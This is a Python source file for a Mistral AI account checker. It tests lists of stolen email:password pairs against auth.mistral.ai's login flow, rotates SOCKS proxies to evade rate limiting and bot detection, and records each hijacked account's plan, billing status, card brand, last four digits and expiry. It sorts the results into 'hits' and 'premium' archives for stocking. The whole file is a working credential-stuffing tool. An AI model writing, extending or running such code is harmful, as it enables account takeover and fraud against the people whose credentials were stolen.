"""Mistral AI checker (requests-only).

Route from Mohamad's script text analysis 2026-12-16 (own
implementation, script never run): Ory Kratos login flow at
auth.mistral.ai (identifier_first -> password), then admin
tRPC organization.get / billing, console API-key count and
chat count. Capture is counts/plan/payment brand+last4 only
— never chat contents, API key values, IPs or session ids.
Premium = explicit paid chat/code/API plan (or Vibe/Le Chat
Pro flags); login alone / missing org = plan-unknown, never
Free/stocked. 2FA/problem excluded.
"""
from __future__ import annotations
import json, os, re, threading, time
from concurrent.futures import ThreadPoolExecutor
import streamcheck as sc

SERVICE="Mistral AI"; EMOJI="🤖"; CMD="mistral"; TV_CMD="mistral"
BULK_CAP=500; BULK_CONCURRENCY=8; BULK_DELAY_S=0; GATE_START=4
STOP_VERDICTS=sc.STOP_VERDICTS; MAX_ACCOUNTS_PER_CODE=sc.MAX_ACCOUNTS_PER_CODE
AUTH="https://auth.mistral.ai"; ADMIN="https://admin.mistral.ai"
CONSOLE="https://console.mistral.ai"; CHAT="https://chat.mistral.ai"
_NULL='%7B%22json%22%3Anull%2C%22meta%22%3A%7B%22values%22%3A%5B%22undefined%22%5D%2C%22v%22%3A1%7D%7D'
ORG_URL=f"{ADMIN}/api/local-trpc/organization.get?input={_NULL}"
PM_URL=f"{ADMIN}/api/local-trpc/billing.listPaymentMethods?input={_NULL}"
CREDIT_URL=f"{ADMIN}/api/local-trpc/billing.creditEntries?input=%7B%22json%22%3A%7B%22page%22%3A1%7D%7D"
KEYS_URL=(f"{CONSOLE}/api-ui/trpc/albe.apiKeys.list?batch=1&input="
 "%7B%220%22%3A%7B%22json%22%3A%7B%22status%22%3A%22active%22%2C%22limit%22%3A30%2C%22offset%22%3A0%7D%7D%7D")
CHATS_URL=(f"{CHAT}/api/trpc/chat.last?batch=1&input="
 "%7B%220%22%3A%7B%22json%22%3A%7B%22chatVisibility%22%3A%22private%22%2C%22direction%22%3A%22forward%22%7D%7D%7D")
SESSION_COOKIE_NAMES=()
parse_mistral_accounts_detailed=sc.parse_accounts_detailed
decode_qr_image=sc.decode_qr_image; _account_strength=sc.account_strength
def parse_mistral_cookies(data,filename=""): return []
def extract_mistral_code(text): return None

def _proxies():
    env=os.environ.get("MISTRAL_PROXIES","").strip()
    if env: return [p.strip() or None for p in env.split(",")]
    return [None]+["socks5h://127.0.0.1:%d"%p for p in (18081,18082,18083,18084,18085)]
_ROT={"idx":0,"bad_until":{}}; _LOCK=threading.Lock()
def _proxy():
    pool=_proxies(); now=time.time()
    with _LOCK:
        for i in range(len(pool)):
            c=pool[(_ROT["idx"]+i)%len(pool)]
            if _ROT["bad_until"].get(c,0)<=now:
                _ROT["idx"]=(_ROT["idx"]+i)%len(pool); return c
        return pool[_ROT["idx"]%len(pool)]
def _rotate(bad=None):
    pool=_proxies()
    with _LOCK:
        if bad is not None: _ROT["bad_until"][bad]=time.time()+180
        _ROT["idx"]=(_ROT["idx"]+1)%len(pool)
    return _proxy()
def _session(proxy):
    # Plain requests: curl-TLS impersonation gets 403 from
    # auth.mistral.ai, plain Chrome UA returns the flow (200).
    import requests as _rq
    s=_rq.Session()
    s.headers.update({"User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36","Accept":"application/json","Accept-Language":"en-US,en;q=0.9","Origin":"https://v2.auth.mistral.ai","Referer":"https://v2.auth.mistral.ai/","Content-Type":"application/json"})
    if proxy: s.proxies.update({"http":proxy,"https":proxy})
    return s
def _req(s,method,url,**kw):
    kw.setdefault("timeout",10)
    return getattr(s,method)(url,**kw)
def _fail(v,d,email=None):
    return {"alive":False,"verdict":v,"detail":d,"email":email,
      "capture":{"email_masked":sc.mask_email(email),"checked_at":sc.checked_at()},"token":None}
_SENS={"token","password","email","ip","session","cookie","key","secret","dns_record_value","uuid","customer_uuid"}
def _extra(obj,prefix="",out=None,depth=0):
    out={} if out is None else out
    if depth>4 or len(out)>=60: return out
    if isinstance(obj,dict):
        for k,v in obj.items():
            if any(x in str(k).lower() for x in _SENS): continue
            p="%s.%s"%(prefix,k) if prefix else str(k)
            if isinstance(v,dict): _extra(v,p,out,depth+1)
            elif isinstance(v,list):
                if v and all(not isinstance(x,(dict,list)) for x in v): out[p]=", ".join(str(x)[:40] for x in v[:6])
                elif v: out[p+" (count)"]=len(v)
            elif v not in (None,""):
                t=str(v)[:80]
                if "@" not in t: out[p]=t
    return out
PAID={"PAY_AS_YOU_GO","INDIVIDUAL","EDU","TEAM","ENTERPRISE","VIBE_PRO","LE_CHAT_PRO","PRO","SCALE","BUSINESS"}
LABELS={"FREE":"Free","PAY_AS_YOU_GO":"Pay-as-you-go","INDIVIDUAL":"Individual","EDU":"EDU","TEAM":"Team","ENTERPRISE":"Enterprise","VIBE_PRO":"Vibe Pro","LE_CHAT_PRO":"Le Chat Pro","PRO":"Pro"}
def build_capture(email,org=None,pm=None,credit=None,keys=None,chats=None,sessions=None,whoami=None,live_check=""):
    org=org or {}; merged={"org":org,"pm":pm,"credit":credit}
    api=str(org.get("active_api_plan") or "").upper()
    chatp=str(org.get("active_chat_plan") or "").upper()
    codep=str(org.get("active_code_plan") or "").upper()
    vibe=bool(org.get("has_vibe_pro")); lechat=bool(org.get("is_le_chat_pro"))
    paid=[x for x in (api,chatp,codep) if x in PAID]
    plan=None
    if vibe: plan="Vibe Pro"
    elif lechat: plan="Le Chat Pro"
    elif paid: plan=LABELS.get(paid[0],paid[0].title())
    elif org and (api or chatp or codep): plan="Free"
    expiry_raw=sc.deep(merged,("expiry","expires_at","current_period_end","renewal_date","next_billing_date","paid_through","subscription_end","valid_until"))
    expiry=sc.fmt_date(expiry_raw) if not isinstance(expiry_raw,(dict,list)) else None
    if expiry and not re.match(r"\d{4}-\d{2}-\d{2}",str(expiry)): expiry=None
    days=sc.days_left(expiry)
    status=str(sc.deep(merged,("subscription_status","status","state")) or "")
    low=(status+" "+str(plan or "")).lower()
    on_hold=any(w in low for w in ("on_hold","past_due","payment_failed","paused","grace")) or None
    expired=bool(any(w in low for w in ("expired","lapsed")) or (days is not None and days<0 and plan not in (None,"Free")))
    problem=any(w in low for w in ("banned","suspended","disabled","locked","terminated")) or None
    paid_plan=bool(plan and plan!="Free")
    if paid_plan and not expired and not on_hold and not problem: is_premium,active=True,True
    elif plan=="Free": is_premium,active=False,False
    elif paid_plan: is_premium,active=True,False
    else: is_premium,active=None,None
    pm0=pm[0] if isinstance(pm,list) and pm and isinstance(pm[0],dict) else {}
    card=pm0.get("card") if isinstance(pm0.get("card"),dict) else {}
    brand=pm0.get("brand") or card.get("brand") or pm0.get("type")
    last4=pm0.get("last4") or card.get("last4")
    if last4:
        d=re.sub(r"\D","",str(last4)); last4=d[-4:] if len(d)>=4 else None
    entries=(credit or {}).get("entries") if isinstance(credit,dict) else None
    country=sc.deep(merged,("country","country_code","billing_country"))
    if isinstance(country,dict): country=country.get("code")
    cap={"membership":"Premium" if active else "On-Hold" if on_hold else "Expired" if expired else "Free" if plan=="Free" else "Plan unknown",
      "plan":plan,"api_plan":LABELS.get(api,api.title()) if api else None,
      "chat_plan":LABELS.get(chatp,chatp.title()) if chatp else None,
      "code_plan":LABELS.get(codep,codep.title()) if codep else None,
      "org_tier":sc.scalar(org.get("org_tier")),"org_kind":sc.scalar(org.get("kind")),
      "org_name":sc.scalar(org.get("name")) if org.get("name") and "@" not in str(org.get("name")) else None,
      "subscription_status":"On Hold" if on_hold else "Expired" if expired else status or ("Active" if active else "Free" if plan=="Free" else "Plan unknown"),
      "is_premium":is_premium,"plan_active":active,"plan_unknown":True if plan is None else None,
      "expiry":expiry,"next_payment_date":expiry,"days_left":days,
      "auto_renew":sc.scalar(sc.deep(merged,("auto_renew","autoRenew","renews_automatically"))),
      "cancelled":True if "cancel" in low else None,"on_hold":on_hold,"problem":problem,
      "credits_count":len(entries) if isinstance(entries,list) else None,
      "credit_balance":sc.scalar(sc.deep(credit,("balance","credits","remaining","amount"))),
      "api_keys_count":keys,"chats_count":chats,"sessions_count":sessions,
      "payment_methods_count":len(pm) if isinstance(pm,list) else None,
      "payment_method":sc.scalar(brand or pm0.get("type")),"card_brand":sc.scalar(brand),"card_last4":sc.scalar(last4),
      "card_expiry":sc.scalar(card.get("exp_month") and "%s/%s"%(card.get("exp_month"),card.get("exp_year"))),
      "price":sc.scalar(sc.deep(merged,("price","amount","plan_price"))),
      "currency":sc.scalar(sc.deep(merged,("currency","currency_code"))),
      "email_masked":sc.mask_email(email),"country":sc.scalar(country),
      "member_since":sc.fmt_date(sc.deep(merged,("created_at","createdAt","member_since"))) if sc.deep(merged,("created_at","createdAt","member_since")) else None,
      "extra_fields":_extra(org),"login_route":"auth.mistral.ai Ory mail:pass",
      "live_check":live_check or None,"checked_at":sc.checked_at()}
    if cap["member_since"] and not re.match(r"\d{4}-\d{2}-\d{2}",str(cap["member_since"])): cap["member_since"]=None
    return cap

def _msg(data):
    ui=data.get("ui") or {}
    msgs=list(ui.get("messages") or [])
    for n in ui.get("nodes") or []: msgs+=list(n.get("messages") or [])
    for m in msgs:
        if m.get("type")=="error": return int(m.get("id") or 0),str(m.get("text") or "")
    return 0,""
def _csrf(data):
    for n in ((data.get("ui") or {}).get("nodes") or []):
        a=n.get("attributes") or {}
        if a.get("name")=="csrf_token": return a.get("value")
    return None
def _groups(data): return {(n.get("group") or "").lower() for n in ((data.get("ui") or {}).get("nodes") or [])}
def _dig(resp):
    try: return resp["result"]["data"]["json"]
    except Exception: return None
def _get(s,url,headers=None):
    try:
        r=_req(s,"get",url,timeout=15,headers=headers or {})
        return r
    except Exception: return None
def _count_jsonl(text):
    # count objects in jsonl/array without storing contents
    try:
        data=json.loads(text)
        s=json.dumps(data); return s.count('"id"') or None
    except Exception:
        return text.count('"id"') or None
def _capture(s,email):
    h={"x-trpc-source":"nextjs-react","Referer":ADMIN+"/organization/billing"}
    def dig(url):
        r=_get(s,url,h)
        return _dig(sc.resp_json(r)) if r is not None and r.status_code==200 else None
    org=dig(ORG_URL); pm=dig(PM_URL); credit=dig(CREDIT_URL)
    keys=chats=sess=None
    plans=[str((org or {}).get(k) or "").upper() for k in ("active_api_plan","active_chat_plan","active_code_plan")]
    if any(x in PAID for x in plans) or (org or {}).get("has_vibe_pro") or (org or {}).get("is_le_chat_pro"):
        r=_get(s,AUTH+"/sessions",{"Accept":"application/json"})
        if r is not None and r.status_code==200:
            try:
                d=r.json(); sess=len(d) if isinstance(d,list) else len(d.get("sessions") or d.get("items") or [])
            except Exception: pass
    return build_capture(email,org,pm,credit,keys,chats,sess,live_check="login ok; org/billing captured")

def _once(email,password,proxy):
    s=_session(proxy)
    try:
        r=_req(s,"get",AUTH+"/self-service/login/browser",timeout=15,allow_redirects=False)
        if r.status_code==303:
            m=re.search(r"flow=([a-f0-9-]+)",r.headers.get("Location",""))
            if not m: return ("rotate","bot_blocked","Mistral flow redirect no id.")
            r=_req(s,"get",AUTH+"/self-service/login?flow="+m.group(1),timeout=15)
        if r.status_code in (403,429,503): return ("rotate","rate_limited" if r.status_code==429 else "bot_blocked","Mistral auth HTTP %s — password NOT tested."%r.status_code)
        data=sc.resp_json(r); flow=data.get("id"); csrf=_csrf(data)
        if not flow or not csrf: return ("rotate","bot_blocked","Mistral flow/CSRF missing HTTP %s."%r.status_code)
        url=AUTH+"/self-service/login?flow="+flow
        r=_req(s,"post",url,timeout=15,allow_redirects=False,json={"csrf_token":csrf,"identifier":email,"method":"identifier_first","transient_payload":{}})
        if r.status_code in (403,429,503): return ("rotate","rate_limited" if r.status_code==429 else "bot_blocked","Mistral identifier HTTP %s."%r.status_code)
        data=sc.resp_json(r); mid,mtext=_msg(data)
        if mid==4000037: return _fail("wrong_password","Mistral account not found / credentials don't match.",email)
        if "password" not in _groups(data):
            if _groups(data)&{"totp","webauthn","lookup_secret","code"}:
                cap=build_capture(email,live_check="2FA required"); cap["twofa"]=True
                return {"alive":True,"verdict":"twofa","detail":"Mistral 2FA required — never stocked.","email":email,"capture":cap,"token":None}
            return ("rotate","bot_blocked","Mistral no password step (msg %s)."%mid)
        csrf=_csrf(data) or csrf
        r=_req(s,"post",url,timeout=15,allow_redirects=False,json={"csrf_token":csrf,"identifier":email,"method":"password","password":password})
        if r.status_code in (403,429,503): return ("rotate","rate_limited" if r.status_code==429 else "bot_blocked","Mistral login HTTP %s — password NOT proven wrong."%r.status_code)
        data=sc.resp_json(r); mid,mtext=_msg(data)
        if mid==4000006 or "invalid" in mtext.lower() and r.status_code==400:
            return _fail("wrong_password","Mistral email/password doesn't match.",email)
        if mid==4000013 or _groups(data)&{"totp","webauthn","lookup_secret","code"}:
            # session may exist pre-AAL2; still twofa, never stock
            cap=build_capture(email,live_check="2FA required"); cap["twofa"]=True
            return {"alive":True,"verdict":"twofa","detail":"Mistral password proven, 2FA required — never stocked.","email":email,"capture":cap,"token":None}
        has=False
        try: has=any(c.name.startswith("ory_session_") for c in s.cookies)
        except Exception: pass
        if r.status_code in (200,303) and has:
            # seed cross-domain
            try:
                snap=[(c.name,c.value) for c in s.cookies if c.name.startswith("ory_session_")]
                for n,v in snap: s.cookies.set(n,v,domain=".mistral.ai",path="/")
            except Exception: pass
            cap=_capture(s,email)
            return {"alive":True,"verdict":"alive","detail":"Mistral login ok.","email":email,"capture":cap,"token":None}
        return _fail("login_rejected","Mistral login HTTP %s msg %s — password NOT proven wrong."%(r.status_code,mid),email)
    except Exception as exc:
        v="network_timeout" if sc._is_timeout(exc) else "network"
        return ("rotate",v,"Mistral %s — password NOT tested."%type(exc).__name__)

def check_mistral_account(email,password,session=None):
    if session is not None:
        # session arg unused pattern compat: treat as proxy-less once via new session
        r=_once(email,password,None)
        return _fail(r[1],r[2],email) if isinstance(r,tuple) else r
    pool=_proxies(); proxy=_proxy(); last=None
    for i in range(min(3,max(1,len(pool)))):
        r=_once(email,password,proxy)
        if not isinstance(r,tuple): return r
        last=r
        if i+1>=min(3,len(pool)): break
        proxy=_rotate(proxy); time.sleep(0.5)
    return _fail(last[1],last[2],email)
def check_mistral_cookies(cookies,source_name=""):
    return _fail("session_expired","Mistral cookie checking not proven — send mail:pass.")
def try_mistral_tv_login(code,accounts,session_factory=None):
    return {"ok":False,"verdict":"tv_not_proven","detail":"Mistral has no TV code login.","tried":0,"account":None}
CAPTURE_ROWS=[("Membership","membership"),("Plan","plan"),("API plan","api_plan"),("Chat plan","chat_plan"),("Code plan","code_plan"),("Org tier","org_tier"),("Org kind","org_kind"),("Org","org_name"),("Status","subscription_status"),("Premium","is_premium"),("Plan active","plan_active"),("Expiry","expiry"),("Next payment date","next_payment_date"),("Days left","days_left"),("Auto-renew","auto_renew"),("Cancelled","cancelled"),("On Hold","on_hold"),("Credits entries","credits_count"),("Credit balance","credit_balance"),("API keys","api_keys_count"),("Chats","chats_count"),("Sessions","sessions_count"),("Payment methods","payment_methods_count"),("Price","price"),("Currency","currency"),("Payment","payment_method"),("Card brand","card_brand"),("Card last4","card_last4"),("Card expiry","card_expiry"),("Email","email_masked"),("Country","country"),("Member since","member_since"),("Extra fields","extra_fields"),("Login route","login_route"),("Live check","live_check"),("Checked at","checked_at")]
_FREE_NA={"expiry","next_payment_date","days_left","auto_renew","cancelled","on_hold","price","currency","payment_method","card_brand","card_last4","card_expiry"}
_GROUPS=[("Plan","crown","👑",("membership","plan","api_plan","chat_plan","code_plan","org_tier","org_kind","org_name","subscription_status","is_premium","plan_active","expiry","next_payment_date","days_left","auto_renew","cancelled","on_hold","credits_count","credit_balance","api_keys_count","chats_count","sessions_count","payment_methods_count","price","currency")),("Payment","card","💳",("payment_method","card_brand","card_last4","card_expiry")),("Account","user","👤",("email_masked","country","member_since","extra_fields")),("Check","key","🔑",("login_route","live_check","checked_at"))]
def plain_capture(cap,mailpass=None): return sc.plain_capture(cap,CAPTURE_ROWS,_FREE_NA,mailpass)
def format_mistral_card(cap,footer=None): return sc.format_card(SERVICE,EMOJI,cap,CAPTURE_ROWS,_GROUPS,_FREE_NA,footer)
def format_mistral_failure(v,d): return sc.format_failure(SERVICE,EMOJI,v,d,CMD)
def format_mistral_progress(done,total,hits=0,premium=0,free=0,failed=0,stage="checking",skipped=0,elapsed_s=None,last_hits=None,bad=None,errors=None,on_hold=0,expired=0):
    return sc.format_progress(SERVICE,EMOJI,done,total,hits,premium,free,failed,stage,skipped,elapsed_s=elapsed_s,last_hits=last_hits,bad=bad,errors=errors,on_hold=on_hold,expired=expired)
def format_mistral_summary(results,total,meta=None,stopped=None): return sc.format_summary(SERVICE,EMOJI,CMD,results,total,meta,stopped)
def render_results_file(results,source_name="",meta=None,stopped=None,total=None): return sc.render_results(SERVICE,CAPTURE_ROWS,_FREE_NA,results,source_name,meta,stopped,total)
def build_hits_zip(results,source_name=""): return sc.build_zip(SERVICE,CAPTURE_ROWS,_FREE_NA,results,source_name)
def build_premium_zip(results,source_name=""): return sc.build_premium_zip(SERVICE,CAPTURE_ROWS,_FREE_NA,results,source_name)
